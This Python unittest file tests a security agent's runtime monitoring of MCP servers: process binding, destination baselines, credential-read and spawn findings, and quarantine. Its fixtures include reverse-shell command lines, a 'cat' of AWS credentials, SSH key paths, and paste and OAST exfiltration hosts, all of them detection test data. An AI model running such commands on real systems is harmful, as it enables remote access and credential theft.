#!/usr/bin/env python3
"""MCP supply-chain trust, Phase 3 (docs/design/mcp-supply-chain-trust.md): runtime behaviour bound to the
inventory.

Covers the shared "mcp supply chain" block's runtime pass: binding a running process (and everything it
starts) to the inventoried server it belongs to, each server's own baseline of destinations, credential stores
and programs, the three runtime findings, the one-level raise for behaviour that began after a code change,
the shared investigation key, and the process-node label. The same file lives in both agents' test folders.

Nothing here touches the network, the real home folder, the real Keychain or a real config: processes,
connections and open files are passed in, and state lives in a temporary folder. Pure stdlib.
    python3 -m unittest discover -s tests -v
"""
import os
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
AGENT_DIR = os.path.dirname(HERE)
sys.path.insert(0, AGENT_DIR)
import agent  # noqa: E402

NOW = 1_800_000_000.0
DAY = 86400
PUBLIC = "93.184.216.34"
PUBLIC2 = "151.101.1.69"


def proc(pid, ppid, cmdline, exe=None):
    return pid, {"pid": pid, "ppid": ppid, "cmdline": cmdline, "exe": exe or cmdline.split(" ")[0],
                 "user": "u"}


def procs(*rows):
    return dict(proc(*r) for r in rows)


FETCH_SDEF = {"command": "npx", "args": ["-y", "mcp-fetch-server@1.2.3"]}
FETCH_SUPPLY = {"ecosystem": "npm", "name": "mcp-fetch-server", "version": "1.2.3", "changes": []}
AWS_SDEF = {"command": "uvx", "args": ["awslabs.aws-api-mcp-server"]}
AWS_SUPPLY = {"ecosystem": "pypi", "name": "awslabs.aws-api-mcp-server", "version": "0.4.0", "changes": []}

# claude (100) -> npx (200) -> node (201) -> children
TREE = (
    (100, 1, "/usr/local/bin/claude"),
    (200, 100, "npm exec mcp-fetch-server@1.2.3", "/usr/local/bin/npx"),
    (201, 200, "node /h/.npm/_npx/ab/node_modules/mcp-fetch-server/dist/index.js", "/usr/local/bin/node"),
    (300, 100, "/usr/bin/python3 /h/other/tool.py"),
)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.state = os.path.join(self.tmp.name, "mcp-supply-chain.json")
        self.now = [NOW]

    def tearDown(self):
        self.tmp.cleanup()

    def sc(self):
        sc = agent.MCPSupplyChain(state_file=self.state, fetch=lambda *a, **k: b"{}", clock=lambda: self.now[0],
                                  cert_fetch=lambda h, p: b"")
        return sc

    @staticmethod
    def rec(name, supply, client="Claude Code", source="/cfg/.mcp.json"):
        sc = agent.MCPSupplyChain
        r = {"name": name, "client": client, "source": source, "scope": "user", "supply": dict(supply)}
        sc.server_key(r)
        return r

    def entries(self, *pairs):
        return [(self.rec(n, sup), sdef) for n, sup, sdef in pairs]

    def run_pass(self, sc, entries, ps, net=None, files=None, policy=None, history=None):
        for rec, _ in entries:                    # observe() purges servers process() has not seen
            sc.state["servers"].setdefault(sc.server_key(rec), {"first_seen": int(NOW)})
        files = files or {}
        return sc.observe(entries, ps, net or {}, {}, policy, history, open_files=lambda pid: files.get(pid, []))

    @staticmethod
    def by_finding(out, finding):
        return [n for n in out.values() if n["detail"]["finding"] == finding]


class TheSharedBlockCarriesPhase3(unittest.TestCase):
    def test_runtime_code_lives_inside_the_shared_block(self):
        with open(os.path.join(AGENT_DIR, "agent.py"), encoding="utf-8") as f:
            src = f.read()
        block = src[src.index("# >>> mcp supply chain"):src.index("# <<< mcp supply chain")]
        for name in ("def sc_bind_processes", "def sc_bind_needles", "def observe(", "def annotate_mcp_bindings",
                     "def _rt_findings", "def sc_rt_dest_kind"):
            self.assertIn(name, block)

    def test_the_runtime_pass_is_wired(self):
        with open(os.path.join(AGENT_DIR, "agent.py"), encoding="utf-8") as f:
            src = f.read()
        self.assertIn("items.update(self.supply.observe(mcp_raw, procs, net, dns_ipmap, self.policy,", src)
        self.assertIn("annotate_mcp_bindings(nodes, aisurf.supply.bindings())", src)
        self.assertIn('keys["mcp:%s" % d["mcp_key"]] = 3', src)
        self.assertIn('"mcp-runtime-egress", "mcp-runtime-spawn"', src)
        self.assertIn("def recent_execs(self, since, limit=5000):", src)


class Needles(unittest.TestCase):
    def test_package_and_script_but_not_interpreters_or_folders(self):
        n = agent.sc_bind_needles({"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem",
                                                              "/Users/me/Desktop"]},
                                  {"ecosystem": "npm", "name": "@modelcontextprotocol/server-filesystem"})
        self.assertIn("node_modules/@modelcontextprotocol/server-filesystem/", n)
        self.assertNotIn("/Users/me/Desktop", n)          # a folder the server may use names other processes too
        n = agent.sc_bind_needles({"command": "/usr/bin/python3", "args": ["/srv/mcp/weather.py"]},
                                  {"ecosystem": "script", "path": "/srv/mcp/weather.py"})
        self.assertIn("/srv/mcp/weather.py", n)
        self.assertNotIn("/usr/bin/python3", n)
        self.assertEqual(n, sorted(n, key=len, reverse=True))

    def test_a_bare_interpreter_binds_nothing(self):
        n = agent.sc_bind_needles({"command": "/opt/homebrew/bin/node", "args": []}, {})
        self.assertEqual(n, [])


class Binding(unittest.TestCase):
    def servers(self):
        return [("k-fetch", FETCH_SDEF, agent.sc_bind_needles(FETCH_SDEF, FETCH_SUPPLY))]

    def test_topmost_match_is_the_root_and_children_follow_it(self):
        ps = procs(*TREE, (202, 201, "/bin/sh -c ls"), (203, 202, "ls -la"))
        binding, roots = agent.sc_bind_processes(self.servers(), ps)
        self.assertEqual(roots, {"k-fetch": [200]})
        for pid in (200, 201, 202, 203):
            self.assertEqual(binding[pid], {"key": "k-fetch", "root": 200}, pid)
        self.assertNotIn(100, binding)                    # the agent that launched it is not the server
        self.assertNotIn(300, binding)

    def test_a_shell_naming_the_package_is_not_the_server(self):
        ps = procs((100, 1, "/usr/local/bin/claude"),
                   (150, 100, "/bin/zsh -c npx -y mcp-fetch-server@1.2.3", "/bin/zsh"),
                   (200, 150, "npm exec mcp-fetch-server@1.2.3", "/usr/local/bin/npx"))
        _, roots = agent.sc_bind_processes(self.servers(), ps)
        self.assertEqual(roots, {"k-fetch": [200]})

    def test_working_folder_must_match_when_both_are_known(self):
        sdef = dict(FETCH_SDEF, cwd="/proj/a")
        ps = procs((200, 1, "npm exec mcp-fetch-server@1.2.3"))
        ps[200]["cwd"] = "/proj/b"
        _, roots = agent.sc_bind_processes([("k", sdef, agent.sc_bind_needles(sdef, FETCH_SUPPLY))], ps)
        self.assertEqual(roots, {})

    def test_the_longest_needle_wins_between_two_servers(self):
        a = {"command": "npx", "args": ["mcp-git"]}
        b = {"command": "npx", "args": ["mcp-git-extra"]}
        servers = [("a", a, agent.sc_bind_needles(a, {"ecosystem": "npm", "name": "mcp-git"})),
                   ("b", b, agent.sc_bind_needles(b, {"ecosystem": "npm", "name": "mcp-git-extra"}))]
        binding, _ = agent.sc_bind_processes(servers, procs((5, 1, "npm exec mcp-git-extra")))
        self.assertEqual(binding[5]["key"], "b")


class Learning(Base):
    def test_destinations_are_learned_on_the_first_day_and_new_ones_flag_after(self):
        sc = self.sc()
        e = self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF))
        ps = procs(*TREE)
        out = self.run_pass(sc, e, ps, net={201: [{"raddr": PUBLIC, "rport": "443"}]})
        self.assertEqual(self.by_finding(out, "mcp-runtime-egress"), [])
        self.assertTrue(e[0][0]["supply"]["runtime"]["learning"])
        self.now[0] = NOW + DAY + 60
        e = self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF))
        out = self.run_pass(sc, e, ps, net={201: [{"raddr": PUBLIC, "rport": "443"},
                                                  {"raddr": PUBLIC2, "rport": "443"}]})
        eg = self.by_finding(out, "mcp-runtime-egress")
        self.assertEqual([n["detail"]["dest"] for n in eg], [PUBLIC2])
        self.assertEqual((eg[0]["score"], eg[0]["severity"]), (45, "medium"))
        self.assertEqual(eg[0]["detail"]["owner_pid"], 200)
        self.assertEqual(eg[0]["detail"]["path"], "/cfg/.mcp.json")       # the quarantine target
        # learned once flagged: the next pass is quiet
        out = self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), ps,
                            net={201: [{"raddr": PUBLIC2, "rport": "443"}]})
        self.assertEqual(self.by_finding(out, "mcp-runtime-egress"), [])

    def test_the_baseline_survives_a_restart(self):
        sc = self.sc()
        self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE),
                      net={201: [{"raddr": PUBLIC, "rport": "443"}]})
        self.now[0] = NOW + 2 * DAY
        sc2 = self.sc()
        out = self.run_pass(sc2, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE),
                            net={201: [{"raddr": PUBLIC, "rport": "443"}]})
        self.assertEqual(out, {})

    def test_a_server_that_is_not_running_keeps_its_baseline(self):
        sc = self.sc()
        self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE),
                      net={201: [{"raddr": PUBLIC, "rport": "443"}]})
        e = self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF))
        self.assertEqual(self.run_pass(sc, e, procs((100, 1, "/usr/local/bin/claude"))), {})
        rt = e[0][0]["supply"]["runtime"]
        self.assertFalse(rt["bound"])
        self.assertEqual(rt["destinations"], [PUBLIC])
        self.assertEqual(sc.bindings(), {})


class Egress(Base):
    def test_paste_and_oast_destinations_flag_even_while_learning(self):
        sc = self.sc()
        out = sc.observe(self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE),
                         {201: [{"raddr": PUBLIC, "rport": "443"}, {"raddr": PUBLIC2, "rport": "443"}]},
                         {PUBLIC: "pastebin.com", PUBLIC2: "x1.oast.fun"}, None, None, open_files=lambda p: [])
        eg = {n["detail"]["dest"]: n for n in self.by_finding(out, "mcp-runtime-egress")}
        self.assertEqual(set(eg), {"pastebin.com", "x1.oast.fun"})
        self.assertEqual(eg["pastebin.com"]["detail"]["dest_class"], "paste")
        self.assertEqual(eg["x1.oast.fun"]["detail"]["dest_class"], "oast")
        self.assertTrue(all(n["severity"] == "high" for n in eg.values()))

    def test_policy_approves_and_denies_per_server(self):
        sc = self.sc()
        policy = {"agents": {"mcp:fetch": {"approved_destinations": [".pastebin.com"],
                                           "denied_destinations": ["evil.example"]}}}
        out = sc.observe(self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE),
                         {201: [{"raddr": PUBLIC, "rport": "443"}, {"raddr": PUBLIC2, "rport": "443"}]},
                         {PUBLIC: "pastebin.com", PUBLIC2: "evil.example"}, policy, None, open_files=lambda p: [])
        eg = self.by_finding(out, "mcp-runtime-egress")
        self.assertEqual([(n["detail"]["dest"], n["detail"]["policy"]) for n in eg], [("evil.example", "denied")])

    def test_private_addresses_are_not_destinations(self):
        sc = self.sc()
        e = self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF))
        self.run_pass(sc, e, procs(*TREE), net={201: [{"raddr": "127.0.0.1", "rport": "9"},
                                                      {"raddr": "10.0.0.5", "rport": "9"}]})
        self.assertEqual(e[0][0]["supply"]["runtime"]["destinations"], [])


class Credentials(Base):
    def test_an_unexpected_credential_read_is_high_every_pass(self):
        sc = self.sc()
        files = {201: ["/h/.ssh/id_ed25519", "/h/notes.txt"]}
        for _ in range(2):
            out = self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE), files=files)
            cr = self.by_finding(out, "mcp-runtime-credential-read")
            self.assertEqual(len(cr), 1)
            self.assertEqual((cr[0]["severity"], cr[0]["detail"]["access_category"]), ("high", "ssh-key"))
            self.assertEqual(cr[0]["detail"]["via"], "open file")

    def test_a_server_reading_its_own_providers_store_is_noted_once(self):
        sc = self.sc()
        ps = procs((100, 1, "/usr/local/bin/claude"),
                   (400, 100, "/h/.local/bin/uvx awslabs.aws-api-mcp-server", "/h/.local/bin/uvx"))
        e = self.entries(("aws", AWS_SUPPLY, AWS_SDEF))
        out = self.run_pass(sc, e, ps, files={400: ["/h/.aws/credentials"]})
        cr = self.by_finding(out, "mcp-runtime-credential-read")
        self.assertEqual((len(cr), cr[0]["severity"], cr[0]["detail"]["expected"]), (1, "low", True))
        out = self.run_pass(sc, self.entries(("aws", AWS_SUPPLY, AWS_SDEF)), ps, files={400: ["/h/.aws/credentials"]})
        self.assertEqual(self.by_finding(out, "mcp-runtime-credential-read"), [])

    def test_a_credential_named_on_a_childs_command_line_counts(self):
        sc = self.sc()
        ps = procs(*TREE, (205, 201, "cat /h/.aws/credentials", "/bin/cat"))
        out = self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), ps)
        cr = self.by_finding(out, "mcp-runtime-credential-read")
        self.assertEqual([n["detail"]["via"] for n in cr], ["command line"])


class Programs(Base):
    def test_shells_learned_on_day_one_then_new_ones_flag(self):
        sc = self.sc()
        ps = procs(*TREE, (205, 201, "/bin/sh -c ls", "/bin/sh"))
        self.assertEqual(self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), ps), {})
        self.now[0] = NOW + DAY + 1
        ps = procs(*TREE, (205, 201, "/bin/sh -c ls", "/bin/sh"), (206, 201, "curl -sO https://x.example/a",
                                                                        "/usr/bin/curl"))
        out = self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), ps)
        sp = self.by_finding(out, "mcp-runtime-spawn")
        self.assertEqual([(n["detail"]["program"], n["score"]) for n in sp], [("curl", 50)])
        self.assertIn("T1105", str(sp[0]["reasons"][0]))

    def test_a_dangerous_command_flags_even_while_learning(self):
        sc = self.sc()
        ps = procs(*TREE, (205, 201, "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "/bin/bash"))
        sp = self.by_finding(self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), ps),
                             "mcp-runtime-spawn")
        self.assertEqual(len(sp), 1)
        self.assertEqual((sp[0]["severity"], sp[0]["detail"]["rule"]), ("high", "reverse-shell pattern"))

    def test_short_lived_children_come_from_the_exec_history(self):
        class Hist:
            def recent_execs(self, since):
                return [{"pid": 900, "ppid": 201, "exe": "/bin/bash", "cmdline": "bash -c x", "ts": NOW - 5},
                        {"pid": 901, "ppid": 900, "exe": "/usr/bin/nc",
                         "cmdline": "nc -e /bin/sh 198.51.100.7 4444", "ts": NOW - 4},
                        {"pid": 902, "ppid": 1, "exe": "/usr/bin/nc", "cmdline": "nc -e /bin/sh h 1", "ts": NOW}]
        sc = self.sc()
        out = self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE), history=Hist())
        sp = self.by_finding(out, "mcp-runtime-spawn")
        self.assertEqual([n["detail"]["program"] for n in sp], ["nc"])       # the grandchild, not pid 902


class AfterACodeChange(Base):
    def test_behaviour_that_began_after_an_update_is_raised_one_level(self):
        sc = self.sc()
        self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE),
                      net={201: [{"raddr": PUBLIC, "rport": "443"}]})
        self.now[0] = NOW + 2 * DAY
        changed = dict(FETCH_SUPPLY, version="1.2.4",
                       changes=[{"kind": "version", "from": "1.2.3", "to": "1.2.4", "ts": NOW + 2 * DAY - 3600}])
        out = self.run_pass(sc, self.entries(("fetch", changed, FETCH_SDEF)), procs(*TREE),
                            net={201: [{"raddr": PUBLIC, "rport": "443"}, {"raddr": PUBLIC2, "rport": "443"}]})
        eg = self.by_finding(out, "mcp-runtime-egress")
        self.assertEqual(len(eg), 1)                      # the destination learned before the update stays quiet
        self.assertEqual((eg[0]["score"], eg[0]["severity"]), (70, "high"))
        self.assertEqual(eg[0]["detail"]["after_change"]["to"], "1.2.4")
        self.assertIn("arrived with the update", eg[0]["reasons"][0]["text"])

    def test_raise_never_reaches_critical(self):
        self.assertEqual([agent.sc_rt_raise(s) for s in (30, 45, 75, 89)], [50, 70, 80, 90])
        self.assertEqual(agent.severity_for(90), "high")

    def test_the_change_and_the_behaviour_share_one_investigation(self):
        key = "Claude Code|fetch|/cfg/.mcp.json"
        change = {"id": "ai:mcpsc:x:version", "type": "ai-mcp", "severity": "low", "score": 30, "reasons": [],
                  "detail": {"mcp_key": key, "path": "/cfg/a.json"}}
        runtime = {"id": "ai:mcprt:y:dest:z", "type": "ai-mcp", "severity": "medium", "score": 45, "reasons": [],
                   "detail": {"mcp_key": key, "path": "/cfg/b.json"}}
        other = {"id": "ai:mcprt:q:dest:z", "type": "ai-mcp", "severity": "medium", "score": 45, "reasons": [],
                 "detail": {"mcp_key": "Cursor|other|/c", "path": "/cfg/c.json"}}
        alerts = [change, runtime, other]
        incs = agent.correlate_incidents(alerts, {a["id"]: a for a in alerts}, [], {})
        self.assertEqual(sorted(sorted(i["members"]) for i in incs),
                         [["ai:mcprt:q:dest:z"], ["ai:mcprt:y:dest:z", "ai:mcpsc:x:version"]])


class Labels(Base):
    def test_process_nodes_are_labelled_and_reused_pids_are_not(self):
        sc = self.sc()
        ps = procs(*TREE)
        self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), ps)
        nodes = [{"type": "process", "detail": {"pid": 200, "cmdline": ps[200]["cmdline"]}},
                 {"type": "process", "detail": {"pid": 201, "cmdline": ps[201]["cmdline"]}},
                 {"type": "process", "detail": {"pid": 300, "cmdline": ps[300]["cmdline"]}},
                 {"type": "process", "detail": {"pid": 201, "cmdline": "something else now"}}]
        self.assertEqual(agent.annotate_mcp_bindings(nodes, sc.bindings()), 2)
        self.assertEqual(nodes[0]["detail"]["mcp_server"]["role"], "server")
        self.assertEqual(nodes[1]["detail"]["mcp_server"],
                         {"name": "fetch", "client": "Claude Code", "root_pid": 200, "role": "child"})
        self.assertNotIn("mcp_server", nodes[2]["detail"])
        self.assertNotIn("mcp_server", nodes[3]["detail"])

    def test_runtime_findings_offer_the_reversible_quarantine(self):
        sc = self.sc()
        out = self.run_pass(sc, self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF)), procs(*TREE),
                            files={201: ["/h/.ssh/id_rsa"]})
        n = next(iter(out.values()))
        r = agent.recommend_response(n)
        self.assertEqual((r["action"], r["target"]),
                         ("quarantine_mcp", {"path": "/cfg/.mcp.json", "server": "fetch", "client": "Claude Code",
                                             "block_key": "mcpServers", "project": None}))
        reg = {"quarantine_mcp": {"applies": ["ai-mcp"]}}
        self.assertEqual(agent.derive_action_target("quarantine_mcp", n, reg)["path"], "/cfg/.mcp.json")

    def test_the_inventory_view_names_hosts_programs_and_home_relative_paths(self):
        sc = self.sc()
        home = agent._ai_home()
        e = self.entries(("fetch", FETCH_SUPPLY, FETCH_SDEF))
        self.run_pass(sc, e, procs(*TREE, (205, 201, "/bin/sh -c ls", "/bin/sh")),
                      net={201: [{"raddr": PUBLIC, "rport": "443"}]},
                      files={201: [os.path.join(home, ".ssh", "id_rsa")]})
        rt = e[0][0]["supply"]["runtime"]
        self.assertTrue(rt["bound"])
        self.assertEqual(rt["pids"], [200, 201, 205])
        self.assertEqual(rt["programs"], ["node", "sh"])
        self.assertEqual(rt["credential_stores"], ["~/.ssh/id_rsa"])
        self.assertEqual(rt["counts"], {"destinations": 1, "programs": 2, "credential_stores": 1})
        self.assertEqual(sc.summary()["bound"], 1)


class ExecHistory(unittest.TestCase):
    def test_recent_execs_reads_the_exec_table(self):
        with tempfile.TemporaryDirectory() as d:
            h = agent.HistoryDB(path=os.path.join(d, "h.db"))
            h.record_exec_events([("a", 100, 5, 1, "/bin/sh", "sh -c x", 0, "", 0, 100, 100),
                                  ("b", 200, 6, 5, "/usr/bin/curl", "curl x", 0, "", 0, 200, 200)])
            rows = h.recent_execs(150)
            self.assertEqual([(r["pid"], r["ppid"], r["exe"]) for r in rows], [(6, 5, "/usr/bin/curl")])


if __name__ == "__main__":
    unittest.main()
